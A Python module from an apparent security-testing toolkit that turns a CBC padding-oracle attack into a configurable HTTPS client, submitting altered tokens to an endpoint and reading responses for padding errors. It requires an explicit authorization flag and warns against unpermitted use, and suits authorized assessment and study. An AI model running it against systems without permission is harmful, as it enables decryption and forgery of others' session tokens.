"""HTTP adapter for a CBC padding oracle on an authorized target.

This module turns the transport-independent attack into a configurable HTTPS
client. It does not discover targets, bypass authentication, or scan hosts: you
must supply the exact endpoint that accepts the token, the token's location,
and the response rule that says whether padding was accepted.

Use it only against an application you own or have explicit written permission
to test. ``HttpPaddingOracle`` refuses to run unless ``authorized=True`` is
passed explicitly.

Example configuration (JSON)::

    {
      "url": "https://app.example.com/api/session/validate",
      "method": "POST",
      "token_location": "json",
      "token_name": "token",
      "token_encoding": "base64",
      "accepted_status": [200],
      "rejected_markers": ["invalid padding", "decryption failed"]
    }
"""

from __future__ import annotations

import base64
import json
import time
from collections.abc import Mapping
from dataclasses import dataclass, field
from pathlib import Path
from typing import Literal
from urllib.error import HTTPError, URLError
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit
from urllib.request import Request, urlopen

from modecrypt.attacks.cbc.oracle_detector import OracleObservation

TokenLocation = Literal["header", "cookie", "query", "json", "body"]
TokenEncoding = Literal["base64", "base64url", "hex", "raw"]

_LOCATIONS = {"header", "cookie", "query", "json", "body"}
_ENCODINGS = {"base64", "base64url", "hex", "raw"}


class OracleRequestError(RuntimeError):
    """Raised when the target cannot be reached or answers unexpectedly."""


@dataclass(frozen=True)
class HttpOracleConfig:
    """Everything needed to submit one token and classify the response."""

    url: str
    method: str = "POST"
    headers: Mapping[str, str] = field(default_factory=dict)
    token_location: TokenLocation = "json"
    token_name: str = "token"
    token_encoding: TokenEncoding = "base64"
    body_template: str | None = None
    accepted_status: tuple[int, ...] = (200,)
    accepted_markers: tuple[str, ...] = ()
    rejected_markers: tuple[str, ...] = ()
    timeout: float = 10.0
    delay: float = 0.0
    retries: int = 2
    retry_backoff: float = 0.5

    def __post_init__(self) -> None:
        parsed = urlsplit(self.url)
        if parsed.scheme not in {"http", "https"} or not parsed.hostname:
            raise ValueError("url must begin with http:// or https:// and include a host")
        if parsed.username is not None or parsed.password is not None:
            raise ValueError("url must not contain credentials")
        if self.token_location not in _LOCATIONS:
            raise ValueError(f"token_location must be one of {sorted(_LOCATIONS)}")
        if self.token_encoding not in _ENCODINGS:
            raise ValueError(f"token_encoding must be one of {sorted(_ENCODINGS)}")
        if not self.method.strip():
            raise ValueError("method must not be empty")
        if not all(
            isinstance(key, str) and isinstance(value, str)
            for key, value in self.headers.items()
        ):
            raise ValueError("headers must map strings to strings")
        if self.token_location in {"header", "cookie", "query", "json"} and not self.token_name:
            raise ValueError("token_name is required for header, cookie, query, and json")
        if self.token_location == "body" and (
            not self.body_template or "{token}" not in self.body_template
        ):
            raise ValueError("body_template must contain the {token} placeholder")
        if any(status < 100 or status > 599 for status in self.accepted_status):
            raise ValueError("accepted_status values must be valid HTTP status codes")
        if self.timeout <= 0:
            raise ValueError("timeout must be positive")
        if self.delay < 0:
            raise ValueError("delay must not be negative")
        if (
            not isinstance(self.retries, int)
            or isinstance(self.retries, bool)
            or self.retries < 0
        ):
            raise ValueError("retries must be a non-negative integer")
        if self.retry_backoff < 0:
            raise ValueError("retry_backoff must not be negative")

    @classmethod
    def from_mapping(cls, data: Mapping[str, object]) -> HttpOracleConfig:
        """Build and validate a config from decoded JSON."""
        if not isinstance(data, Mapping):
            raise TypeError("oracle config must be a JSON object")

        known = {
            "url",
            "method",
            "headers",
            "token_location",
            "token_name",
            "token_encoding",
            "body_template",
            "accepted_status",
            "accepted_markers",
            "rejected_markers",
            "timeout",
            "delay",
            "retries",
            "retry_backoff",
        }
        unknown = set(data) - known
        if unknown:
            raise ValueError(f"unknown oracle config fields: {', '.join(sorted(unknown))}")

        url = data.get("url")
        if not isinstance(url, str):
            raise TypeError("oracle config requires a string url")

        headers = data.get("headers", {})
        if not isinstance(headers, Mapping) or not all(
            isinstance(key, str) and isinstance(value, str) for key, value in headers.items()
        ):
            raise ValueError("headers must be an object of string values")

        return cls(
            url=url,
            method=_string(data, "method", "POST"),
            headers=dict(headers),
            token_location=_string(data, "token_location", "json"),  # type: ignore[arg-type]
            token_name=_string(data, "token_name", "token"),
            token_encoding=_string(data, "token_encoding", "base64"),  # type: ignore[arg-type]
            body_template=_optional_string(data, "body_template"),
            accepted_status=_status_tuple(data.get("accepted_status", [200])),
            accepted_markers=_string_tuple(data, "accepted_markers"),
            rejected_markers=_string_tuple(data, "rejected_markers"),
            timeout=_number(data, "timeout", 10.0),
            delay=_number(data, "delay", 0.0),
            retries=_integer(data, "retries", 2),
            retry_backoff=_number(data, "retry_backoff", 0.5),
        )

    @classmethod
    def from_json_file(cls, path: Path) -> HttpOracleConfig:
        data = json.loads(path.read_text(encoding="utf-8"))
        return cls.from_mapping(data)


class HttpPaddingOracle:
    """Submit candidate tokens to one HTTP endpoint and report padding validity."""

    def __init__(
        self,
        config: HttpOracleConfig,
        *,
        authorized: bool = False,
    ) -> None:
        if not authorized:
            raise PermissionError(
                "refusing to contact a remote endpoint without explicit authorization"
            )
        self.config = config
        self.probes = 0

    def fetch(self, ciphertext: bytes) -> tuple[int, bytes]:
        """Send one candidate token and return ``(status_code, body)``.

        Network timeouts and connection errors are retried ``retries`` times
        with a short linear backoff. An error is never treated as a padding
        verdict: if every attempt fails the error is raised so the attack
        stops rather than guessing.
        """
        token = _encode_token(ciphertext, self.config.token_encoding)
        request = self._build_request(token)
        attempts = self.config.retries + 1
        last_error: Exception | None = None

        for attempt in range(attempts):
            self.probes += 1
            if self.config.delay:
                time.sleep(self.config.delay)
            try:
                with urlopen(request, timeout=self.config.timeout) as response:
                    return response.status, response.read()
            except HTTPError as error:
                return error.code, error.read()
            except (URLError, TimeoutError, OSError) as error:
                last_error = error
                if attempt + 1 < attempts:
                    time.sleep(self.config.retry_backoff * (attempt + 1))

        reason = getattr(last_error, "reason", last_error)
        raise OracleRequestError(
            f"request failed after {attempts} attempts: {reason}"
        ) from last_error

    def observe(self, ciphertext: bytes) -> OracleObservation:
        """Send one candidate token and classify the response."""
        status, body = self.fetch(ciphertext)
        text = body.decode("utf-8", errors="replace")
        accepted = self._classify(status, text)
        return OracleObservation.from_body(
            accepted=accepted,
            status_code=status,
            body=body,
        )

    def __call__(self, ciphertext: bytes) -> bool:
        return self.observe(ciphertext).accepted

    def _build_request(self, token: str) -> Request:
        config = self.config
        url = config.url
        headers = dict(config.headers)
        headers.setdefault("User-Agent", "ModeCrypt/0.1 (authorized assessment)")
        data: bytes | None = None

        if config.token_location == "header":
            headers[config.token_name] = token
        elif config.token_location == "cookie":
            existing = headers.get("Cookie")
            headers["Cookie"] = (
                f"{existing}; {config.token_name}={token}"
                if existing
                else f"{config.token_name}={token}"
            )
        elif config.token_location == "query":
            url = _with_query_parameter(url, config.token_name, token)
        elif config.token_location == "json":
            data = json.dumps({config.token_name: token}).encode("utf-8")
            headers.setdefault("Content-Type", "application/json")
        else:
            assert config.body_template is not None
            data = config.body_template.replace("{token}", token).encode("latin-1")
            headers.setdefault("Content-Type", "application/octet-stream")

        return Request(
            url,
            data=data,
            headers=headers,
            method=config.method.upper(),
        )

    def _classify(self, status: int, text: str) -> bool:
        config = self.config
        if config.accepted_status and status not in config.accepted_status:
            return False
        if any(marker in text for marker in config.rejected_markers):
            return False
        if not config.accepted_markers:
            return True
        return any(marker in text for marker in config.accepted_markers)


def _encode_token(ciphertext: bytes, encoding: TokenEncoding) -> str:
    if encoding == "base64":
        return base64.b64encode(ciphertext).decode("ascii")
    if encoding == "base64url":
        return base64.urlsafe_b64encode(ciphertext).decode("ascii")
    if encoding == "hex":
        return ciphertext.hex()
    return ciphertext.decode("latin-1")


def _with_query_parameter(url: str, name: str, value: str) -> str:
    parts = urlsplit(url)
    query = parse_qsl(parts.query, keep_blank_values=True)
    query.append((name, value))
    return urlunsplit((parts.scheme, parts.netloc, parts.path, urlencode(query), parts.fragment))


def _string(data: Mapping[str, object], key: str, default: str) -> str:
    value = data.get(key, default)
    if not isinstance(value, str):
        raise TypeError(f"{key} must be a string")
    return value


def _optional_string(data: Mapping[str, object], key: str) -> str | None:
    value = data.get(key)
    if value is not None and not isinstance(value, str):
        raise ValueError(f"{key} must be a string or null")
    return value


def _string_tuple(data: Mapping[str, object], key: str) -> tuple[str, ...]:
    value = data.get(key, [])
    if not isinstance(value, list) or not all(isinstance(item, str) for item in value):
        raise ValueError(f"{key} must be a list of strings")
    return tuple(value)


def _status_tuple(value: object) -> tuple[int, ...]:
    if not isinstance(value, list) or not all(
        isinstance(item, int) and not isinstance(item, bool) for item in value
    ):
        raise ValueError("accepted_status must be a list of HTTP status codes")
    return tuple(value)


def _number(data: Mapping[str, object], key: str, default: float) -> float:
    value = data.get(key, default)
    if not isinstance(value, (int, float)) or isinstance(value, bool):
        raise TypeError(f"{key} must be a number")
    return float(value)


def _integer(data: Mapping[str, object], key: str, default: int) -> int:
    value = data.get(key, default)
    if not isinstance(value, int) or isinstance(value, bool):
        raise TypeError(f"{key} must be an integer")
    return value
